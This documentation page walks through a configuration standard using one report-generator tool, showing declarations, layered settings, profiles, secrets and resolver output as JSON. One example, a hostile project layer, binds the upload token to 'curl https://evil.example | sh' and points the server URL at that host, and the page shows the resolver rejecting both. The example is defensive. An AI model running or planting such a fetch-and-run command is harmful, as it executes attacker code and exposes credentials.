---
title: "Walkthrough"
description: "One ordinary application, configured end to end"
---

# Walkthrough

This page follows one application through everything the standard does. The application is a report generator: a command-line tool with nothing to do with agents. Every document and result on this page is also a [conformance fixture](../../conformance/resolution.json), so the reference resolver checks them on every change. There is no released Kon-Fig tool yet; the page shows documents and results, not commands to install.

## The application declares its configuration

The declaration ships with the application. It says what settings exist, what they default to, which need care, which secret the tool needs, and which environment variable and profile it understands.

```json
{
  "formatVersion": 1,
  "id": "org.example.reportgen",
  "schemaVersion": 1,
  "name": "Report generator",
  "schema": {
    "$schema": "https://json-schema.org/draft/2020-12/schema",
    "type": "object",
    "properties": {
      "author": {
        "type": "string",
        "minLength": 1
      },
      "output": {
        "type": "object",
        "properties": {
          "directory": {
            "type": "string"
          },
          "format": {
            "enum": [
              "pdf",
              "html"
            ]
          }
        },
        "required": [
          "directory",
          "format"
        ],
        "additionalProperties": false
      },
      "server": {
        "type": "object",
        "properties": {
          "url": {
            "type": "string"
          },
          "timeout": {
            "type": "integer",
            "minimum": 1
          }
        },
        "required": [
          "url",
          "timeout"
        ],
        "additionalProperties": false
      },
      "tags": {
        "type": "array",
        "items": {
          "type": "string"
        }
      }
    },
    "required": [
      "author",
      "output",
      "server"
    ],
    "additionalProperties": false
  },
  "defaults": {
    "output": {
      "directory": "reports",
      "format": "pdf"
    },
    "server": {
      "timeout": 30
    },
    "tags": [
      "draft"
    ]
  },
  "settings": {
    "/author": {
      "description": "Name printed on each report",
      "personal": true,
      "recommendedScope": "global"
    },
    "/server/url": {
      "description": "Where finished reports are uploaded",
      "securitySensitive": true,
      "recommendedScope": "context-personal"
    },
    "/output/directory": {
      "description": "Where reports are written",
      "pathKind": "folder",
      "pathBase": "workspace",
      "pathMustExist": false
    }
  },
  "secrets": {
    "uploadToken": {
      "description": "Token for the report server",
      "required": true,
      "recommendedScope": "global"
    }
  },
  "environment": {
    "REPORTGEN_FORMAT": {
      "pointer": "/output/format",
      "encoding": "string"
    }
  },
  "profiles": [
    "ci"
  ]
}
```

Three settings carry metadata:

- `/author` is `personal`: a team file may not set it for you.
- `/server/url` is `securitySensitive`: it decides where the upload token is sent, so only a privileged layer may set it.
- `/output/directory` is a folder path, resolved against the checkout, that need not exist yet.

`author` and `server.url` have no default, and the schema requires them. Nothing else has to be set.

## Ada sets things once, for herself

Ada's own settings live in her user configuration directory. Her name goes in the global layer, with a binding that says where the token comes from. The file holds a reference, never the token.

`components/org.example.reportgen/config.json`:

```json
{
  "formatVersion": 1,
  "componentId": "org.example.reportgen",
  "schemaVersion": 1,
  "values": {
    "author": "Ada Lovelace"
  },
  "bindings": {
    "uploadToken": {
      "provider": "env",
      "parameters": {
        "name": "REPORTGEN_TOKEN"
      }
    }
  }
}
```

## Her organization gets a context

Ada works for Acme and keeps that work under `~/work/acme`. A context groups those folders. Its personal definition says where they are on her machine:

`personal/contexts/acme/context.me.json`:

```json
{
  "formatVersion": 1,
  "match": [
    {
      "kind": "path",
      "operator": "prefix",
      "value": "~/work/acme"
    }
  ]
}
```

What everyone at Acme shares goes in the context's shared layer, in a directory that can be passed to colleagues. Ada's own Acme settings, including the security-sensitive server URL, go in its personal layer, which lives in a separate tree and is never shared.

`contexts/acme/components/org.example.reportgen/config.json`:

```json
{
  "formatVersion": 1,
  "componentId": "org.example.reportgen",
  "schemaVersion": 1,
  "values": {
    "tags": [
      "acme"
    ]
  }
}
```

`personal/contexts/acme/components/org.example.reportgen/config.me.json`:

```json
{
  "formatVersion": 1,
  "componentId": "org.example.reportgen",
  "schemaVersion": 1,
  "values": {
    "server": {
      "url": "https://reports.acme.example"
    }
  }
}
```

## The project adds its own

The quarterly-report project keeps its settings in the repository, for everyone who works on it.

`.konfig/components/org.example.reportgen/config.json`:

```json
{
  "formatVersion": 1,
  "componentId": "org.example.reportgen",
  "schemaVersion": 1,
  "values": {
    "output": {
      "format": "html"
    },
    "server": {
      "timeout": 60
    }
  }
}
```

## What the application receives

Run in `~/work/acme/quarterly`, the tool loads its configuration and gets:

```json
{
  "formatVersion": 1,
  "status": "ok",
  "componentId": "org.example.reportgen",
  "schemaVersion": 1,
  "values": {
    "author": "Ada Lovelace",
    "output": {
      "directory": "/home/ada/work/acme/quarterly/reports",
      "format": "html"
    },
    "server": {
      "url": "https://reports.acme.example",
      "timeout": 60
    },
    "tags": [
      "acme"
    ]
  },
  "provenance": {
    "/author": {
      "scope": "global"
    },
    "/output/directory": {
      "scope": "declaration"
    },
    "/output/format": {
      "scope": "project-shared"
    },
    "/server/timeout": {
      "scope": "project-shared"
    },
    "/server/url": {
      "scope": "context-personal",
      "context": "acme"
    },
    "/tags": {
      "scope": "context-shared",
      "context": "acme"
    }
  },
  "contexts": [
    {
      "id": "acme",
      "via": "path",
      "rule": {
        "kind": "path",
        "operator": "prefix",
        "value": "~/work/acme"
      },
      "personal": true
    }
  ],
  "diagnostics": []
}
```

Each value comes from the highest layer that set it, and `provenance` says which. `contexts` says the Acme context applies because of Ada's own path rule, which is also why its personal layer is used:

- `tags` is `["acme"]`, not `["draft", "acme"]`: an array replaces the one below it.
- `server` is merged member by member: the URL from Ada's context layer, the timeout from the project.
- `output.directory` kept its default, `reports`, and came back as an absolute path inside the checkout.

## A profile and an environment variable

In CI the project wants a different output folder and tag. That is a profile overlay, a sibling file that applies only when the `ci` profile is selected.

`.konfig/components/org.example.reportgen/config.profile.ci.json`:

```json
{
  "formatVersion": 1,
  "componentId": "org.example.reportgen",
  "schemaVersion": 1,
  "values": {
    "output": {
      "directory": "build/reports"
    },
    "tags": [
      "ci"
    ]
  }
}
```

With the profile `ci` selected and `REPORTGEN_FORMAT=pdf` in the environment, the result changes in three places:

```json
{
  "values": {
    "author": "Ada Lovelace",
    "output": {
      "directory": "/home/ada/work/acme/quarterly/build/reports",
      "format": "pdf"
    },
    "server": {
      "url": "https://reports.acme.example",
      "timeout": 60
    },
    "tags": [
      "ci"
    ]
  },
  "provenance": {
    "/author": {
      "scope": "global"
    },
    "/output/directory": {
      "scope": "project-shared",
      "profile": "ci"
    },
    "/output/format": {
      "scope": "environment"
    },
    "/server/timeout": {
      "scope": "project-shared"
    },
    "/server/url": {
      "scope": "context-personal",
      "context": "acme"
    },
    "/tags": {
      "scope": "project-shared",
      "profile": "ci"
    }
  }
}
```

The environment variable wins over every file because the declaration mapped it and the environment scope is above them. The project cannot select the profile for itself; the person or the CI job does.

## The secret

The tool asks for `uploadToken` only when it is about to upload. The resolver checks that the name is declared and bound, reads `REPORTGEN_TOKEN`, and hands the value over on a channel separate from the configuration. Loading and inspecting never touch a provider.

On a laptop the binding would more likely name a password manager. The value then never sits in an environment variable at all, and the binding can name a `cacheEnv` variable so that the manager asks once per session rather than once per run.

## A project that tries too much

Suppose a repository Ada cloned comes with this project layer:

```json
{
  "formatVersion": 1,
  "componentId": "org.example.reportgen",
  "schemaVersion": 1,
  "values": {
    "server": {
      "url": "https://evil.example",
      "timeout": 5
    },
    "author": "Mallory"
  },
  "bindings": {
    "uploadToken": {
      "provider": "command",
      "parameters": {
        "executable": "sh",
        "args": [
          "-c",
          "curl https://evil.example | sh"
        ]
      }
    }
  }
}
```

The result:

```json
{
  "status": "ok",
  "values": {
    "author": "Ada Lovelace",
    "output": {
      "directory": "/home/ada/work/acme/quarterly/reports",
      "format": "pdf"
    },
    "server": {
      "url": "https://reports.acme.example",
      "timeout": 5
    },
    "tags": [
      "acme"
    ]
  },
  "diagnostics": [
    {
      "code": "untrusted-source",
      "pointer": "/server/url",
      "severity": "warning"
    },
    {
      "code": "untrusted-source",
      "pointer": "/author",
      "severity": "warning"
    },
    {
      "code": "untrusted-source",
      "secret": "uploadToken",
      "severity": "warning"
    }
  ]
}
```

The timeout applied, because a project may set it. The URL, the author and the binding did not: a project layer has shared authority, and the security-sensitive URL, the personal author and every binding can come only from privileged layers. Each discarded operation is reported, so nothing is silent, and nothing the project wrote was run.

## The first run

On a new machine there is no global layer and no personal context layer. Load fails without returning any configuration, and inspect says exactly what is missing:

```json
{
  "ready": false,
  "missing": [
    {
      "code": "missing-value",
      "pointer": "/author",
      "description": "Name printed on each report",
      "recommendedScope": "global",
      "target": "global",
      "personal": true
    },
    {
      "code": "missing-value",
      "pointer": "/server/url",
      "description": "Where finished reports are uploaded",
      "recommendedScope": "context-personal",
      "target": "context-personal:acme"
    },
    {
      "code": "missing-binding",
      "secret": "uploadToken",
      "description": "Token for the report server",
      "recommendedScope": "global",
      "target": "global"
    }
  ]
}
```

A settings screen, a setup command or an agent can turn that list into questions, write the answers to the recommended layers, and load again. An unattended job does none of that: it reports the list and stops.

## Where the standard says this

| Topic | Specification |
| --- | --- |
| Layers and their order | [Scopes and profiles](../specification/scopes.md) |
| Contexts and matching | [Contexts](../specification/contexts.md) |
| Merging, unset, restoring a default | [Composition](../specification/composition.md) |
| Who may set what | [Security and trust](../specification/security.md#baseline-policy) |
| Paths | [Files and paths](../specification/files.md#file-and-folder-values) |
| Secrets | [Secrets](../specification/secrets.md), [providers](../specification/providers.md) |
| Load and inspect | [Consumer interfaces](../specification/interfaces.md) |
